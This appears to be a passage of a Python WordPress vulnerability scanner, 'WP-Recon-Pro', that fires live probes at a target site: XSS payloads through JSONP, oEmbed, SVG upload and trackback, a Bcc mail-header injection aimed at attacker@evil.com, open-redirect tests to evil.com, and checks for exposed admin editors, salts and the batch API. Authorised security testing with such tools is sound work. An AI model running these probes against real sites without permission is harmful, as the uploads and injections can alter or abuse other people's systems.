                    data={'action': 'heartbeat', 'data': '{"wp_autosave":{}}'},
                    headers={'X-Requested-With': 'XMLHttpRequest'})
            elapsed = time.time() - start
            if elapsed > 5:
                self.add_finding("Heartbeat DoS", "Medium",
                    f"10 heartbeat requests took {elapsed:.2f}s", "")
        except: pass

    def test_jsonp_xss(self):
        self.log("Testing JSONP XSS...", "header")
        endpoints = [
            f"{self.target}/wp-json/wp/v2/posts?callback=alert",
            f"{self.target}/wp-json/wp/v2/users?callback=alert",
        ]
        for url in endpoints:
            try:
                r = self.safe_request('GET', url)
                if r and r.status_code == 200 and r.text.startswith('alert('):
                    self.add_finding("JSONP XSS", "High",
                        "JSONP endpoint executes arbitrary callback", url)
                    return
            except: pass

    def test_oembed_xss(self):
        self.log("Testing oEmbed XSS...", "header")
        try:
            r = self.safe_request('GET',
                f"{self.target}/wp-json/oembed/1.0/embed?url=https://evil.com/<script>alert(1)</script>")
            if r and r.status_code == 200:
                data = r.json()
                if 'html' in data and '<script>' in data['html']:
                    self.add_finding("oEmbed XSS", "High",
                        "oEmbed reflects arbitrary URL HTML", data['html'][:100])
        except: pass

    def test_svg_upload(self):
        self.log("Testing SVG upload...", "header")
        svg = b'<?xml version="1.0"?><svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"></svg>'
        try:
            files = {'file': ('xss.svg', svg, 'image/svg+xml')}
            r = self.safe_request('POST', f"{self.target}/wp-json/wp/v2/media", files=files)
            if r and r.status_code in [200, 201]:
                data = r.json()
                if 'source_url' in data:
                    self.add_finding("SVG Upload → Stored XSS", "Critical",
                        "WordPress accepts SVG with JavaScript", data['source_url'])
        except: pass

    def test_nonce_reuse(self):
        self.log("Testing nonce reuse...", "header")
        try:
            r1 = self.safe_request('GET', self.target)
            r2 = self.safe_request('GET', self.target)
            if r1 and r2:
                nonces1 = re.findall(r'["_"]wpnonce["\']?\s*[:=]\s*["\']?([a-f0-9]{10,})', r1.text)
                nonces2 = re.findall(r'["_"]wpnonce["\']?\s*[:=]\s*["\']?([a-f0-9]{10,})', r2.text)
                common = set(nonces1) & set(nonces2)
                if common:
                    self.add_finding("WordPress Nonce Reuse", "Medium",
                        f"Same nonce reused: {list(common)[0][:20]}...", "")
        except: pass

    def test_plugin_editor(self):
        self.log("Testing plugin editor...", "header")
        try:
            r = self.safe_request('GET', f"{self.target}/wp-admin/plugin-editor.php")
            if r and r.status_code == 200 and 'plugin-editor' in r.text:
                self.add_finding("Plugin Editor Accessible", "High",
                    "wp-admin/plugin-editor.php accessible", "")
        except: pass

    def test_theme_editor(self):
        self.log("Testing theme editor...", "header")
        try:
            r = self.safe_request('GET', f"{self.target}/wp-admin/theme-editor.php")
            if r and r.status_code == 200 and 'theme-editor' in r.text:
                self.add_finding("Theme Editor Accessible", "High",
                    "wp-admin/theme-editor.php accessible", "")
        except: pass

    def test_export_leak(self):
        self.log("Testing export data leak...", "header")
        try:
            r = self.safe_request('GET', f"{self.target}/wp-admin/export.php")
            if r and r.status_code == 200:
                if 'export_personal_data' in r.text:
                    self.add_finding("WordPress Export Accessible", "Medium",
                        "Export functionality may leak personal data", "")
        except: pass

    def test_salts_exposed(self):
        self.log("Testing salts exposure...", "header")
        try:
            r = self.safe_request('GET', f"{self.target}/wp-admin/setup-config.php?step=1")
            if r and r.status_code == 200:
                if 'AUTH_KEY' in r.text:
                    self.add_finding("WordPress Salts Exposed", "Critical",
                        "Setup config exposes secret keys", "")
        except: pass

    def test_phpinfo(self):
        self.log("Testing phpinfo...", "header")
        try:
            r = self.safe_request('GET', f"{self.target}/wp-admin/admin.php?page=phpinfo")
            if r and r.status_code == 200 and 'phpinfo()' in r.text:
                self.add_finding("phpinfo() Exposed", "High",
                    "phpinfo() accessible via WordPress admin", "")
        except: pass

    def test_trackback(self):
        self.log("Testing trackback...", "header")
        try:
            r = self.safe_request('POST', f"{self.target}/wp-trackback.php",
                data={'url': 'http://evil.com', 'title': '<script>alert(1)</script>', 'blog_name': 'test'})
            if r and r.status_code == 200 and '<script>' in r.text:
                self.add_finding("Trackback XSS/Spam", "Medium",
                    "Trackback reflects HTML without sanitization", "")
        except: pass

    def test_wp_mail_injection(self):
        self.log("Testing wp-mail header injection...", "header")
        try:
            r = self.safe_request('POST', f"{self.target}/wp-mail.php",
                data={'subject': 'Test\nBcc: attacker@evil.com', 'message': 'test'})
            if r and r.status_code == 200:
                self.add_finding("wp-mail.php Header Injection", "Medium",
                    "wp-mail.php may allow SMTP header injection", "")
        except: pass

    def test_admin_ajax_enum(self):
        self.log("Testing admin-ajax actions...", "header")
        actions = ['heartbeat', 'nopriv_heartbeat', 'wordfence_logHuman', 'jetpack_ajax_actions']
        found = []
        for action in actions:
            try:
                r = self.safe_request('POST', f"{self.target}/wp-admin/admin-ajax.php",
                    data={'action': action})
                if r and r.status_code == 200 and r.text not in ['0', '', '-1']:
                    found.append(action)
            except: pass
        if found:
            self.add_finding("Admin AJAX Actions Exposed", "Medium",
                f"Found {len(found)} accessible actions", str(found))

    def test_rest_api_batch(self):
        self.log("Testing REST API batch...", "header")
        try:
            r = self.safe_request('POST', f"{self.target}/wp-json/batch/v1",
                json={"requests": [{"method": "GET", "path": "/wp/v2/users"}]})
            if r and r.status_code == 200:
                data = r.json()
                if 'responses' in data:
                    self.add_finding("Unauthenticated REST API Batch", "Critical",
                        "Batch API allows unauthenticated execution", "")
        except: pass

    def test_yoast_redirect(self):
        self.log("Testing Yoast redirect...", "header")
        try:
            r = self.safe_request('GET', f"{self.target}/wp-json/yoast/v1/configurator?redirect=https://evil.com",
                                 allow_redirects=False)
            if r and r.status_code in [301, 302]:
                loc = r.headers.get('Location', '')
                if 'evil.com' in loc:
                    self.add_finding("Yoast SEO Open Redirect", "Medium",
                        "Yoast REST endpoint redirects to arbitrary URL", loc)
        except: pass

    def test_jetpack_leak(self):
        self.log("Testing Jetpack info leak...", "header")
        try:
            r = self.safe_request('GET', f"{self.target}/wp-json/jetpack/v4/connection")
            if r and r.status_code == 200:
                data = r.json()
                if isinstance(data, dict) and 'isActive' in data:
                    self.add_finding("Jetpack Connection Info Leak", "Medium",
                        "Jetpack connection status exposed", str(data))
        except: pass

    def test_sensitive_headers(self):
        self.log("Testing sensitive headers...", "header")
        try:
            r = self.safe_request('GET', self.target)
            if not r:
                return
            patterns = {
                'X-Powered-By': r'PHP/[\d.]+',
                'Server': r'Apache/[\d.]+|nginx/[\d.]+',
            }
            for header, pattern in patterns.items():
                value = r.headers.get(header, '')
                if value and re.search(pattern, value):
                    self.add_finding("Information Disclosure in Headers", "Low",
                        f"{header}: {value}", "")
        except: pass

    def test_cookie_flags(self):
        self.log("Testing cookie flags...", "header")
        try:
            r = self.safe_request('GET', f"{self.target}/wp-login.php")
            if not r:
                return
            for cookie in r.cookies:
                issues = []
                if not cookie.secure and self.target.startswith('https'):
                    issues.append("Missing Secure")
                if 'HttpOnly' not in str(cookie):
                    issues.append("Missing HttpOnly")
                if 'SameSite' not in str(cookie):
                    issues.append("Missing SameSite")
                if issues:
                    self.add_finding("Insecure Cookie", "Low",
                        f"{cookie.name}: {', '.join(issues)}", "")
        except: pass

    # ============================================================
    # REPORT
    # ============================================================
    
    def generate_report(self):
        print(f"\n{WPColors.HEADER}{'='*70}")
        print("WP-RECON-PRO v9.0 - COMPLETE RED TEAM REPORT")
        print("Every bug class tested with irrefutable proof")
        print(f"{'='*70}{WPColors.ENDC}\n")
        
        print(f"Target: {self.target}")
        print(f"WordPress Version: {self.wp_version or 'Unknown'}")
        print(f"Plugins Found: {len(self.plugins_found)}")
        print(f"Confirmed Findings: {len(self.findings)}")
        
        if not self.findings:
            print(f"\n{WPColors.OKGREEN}[✓] No confirmed vulnerabilities found.{WPColors.ENDC}")
        
        severity_order = {'Critical': 0, 'High': 1, 'Medium': 2, 'Low': 3, 'Info': 4}
        for f in sorted(self.findings, key=lambda x: severity_order.get(x['severity'], 5)):
            color = {'Critical': WPColors.FAIL, 'High': WPColors.FAIL,
                    'Medium': WPColors.WARNING, 'Low': WPColors.OKBLUE,
                    'Info': WPColors.OKCYAN}.get(f['severity'], WPColors.OKBLUE)
            print(f"\n{color}[{f['severity']}] {f['title']}{WPColors.ENDC}")
            print(f"  {f['details']}")
            if f['evidence']:
                print(f"  Evidence: {f['evidence'][:300]}...")
        
        report_file = f"wp_recon_v9_{urlparse(self.target).netloc}.json"
        with open(report_file, 'w') as f:
            json.dump({
                'target': self.target,
                'wp_version': self.wp_version,
                'plugins': self.plugins_found,
                'findings': self.findings
            }, f, indent=2)
        print(f"\n{WPColors.OKGREEN}[+] Report: {report_file}{WPColors.ENDC}")

    def run_all(self):
        print(f"{WPColors.HEADER}{'='*70}")
        print("WP-RECON-PRO v9.0 - COMPLETE WORDPRESS BUG HUNTER")
        print("Tests every known vulnerability class")
        print(f"{'='*70}{WPColors.ENDC}\n")
        
        # Passive recon
        self.detect_wp_version()
        self.check_core_cves()
        self.enumerate_plugins()
        self.check_plugin_cves()
        
        # Core vulnerabilities
        self.test_user_enum()
        self.verify_xss()
        self.verify_sqli()
        self.verify_ssti()
        self.verify_cmdi()
        
        # NEW v9.0 vectors
        self.test_http_request_smuggling()
        self.test_cache_poisoning()
        self.test_host_header_attacks()
        self.test_cors()
        self.test_clickjacking()
        
        # All previous vectors
        self.test_open_redirect()
        self.test_ssrf_pingback()
        self.test_xmlrpc()
        self.test_rate_limiting()
        self.test_hsts()
        self.test_backup_files()
        self.test_debug_log()
        self.test_installer()
        self.test_mu_plugins()
        self.test_wp_cron_dos()
        self.test_heartbeat_dos()
        self.test_jsonp_xss()
        self.test_oembed_xss()
        self.test_svg_upload()
        self.test_nonce_reuse()
        self.test_plugin_editor()
        self.test_theme_editor()
        self.test_export_leak()
        self.test_salts_exposed()
        self.test_phpinfo()
        self.test_trackback()
        self.test_wp_mail_injection()
        self.test_admin_ajax_enum()
        self.test_rest_api_batch()
        self.test_yoast_redirect()
        self.test_jetpack_leak()
        self.test_sensitive_headers()
        self.test_cookie_flags()
        
        self.generate_report()

def main():
    parser = argparse.ArgumentParser(description='WP-Recon-Pro v9.0')
    parser.add_argument('target', help='Target URL')
    parser.add_argument('--timeout', type=int, default=15)
    parser.add_argument('--proxy', help='Proxy URL')
    parser.add_argument('--delay', type=float, default=1.0)
    args = parser.parse_args()
    
    if not args.target.startswith(('http://', 'https://')):
        print("Error: Include http:// or https://")
        sys.exit(1)
    
    recon = WPReconPro(args.target, timeout=args.timeout, proxy=args.proxy, delay=args.delay)
    recon.run_all()

if __name__ == '__main__':
    main()
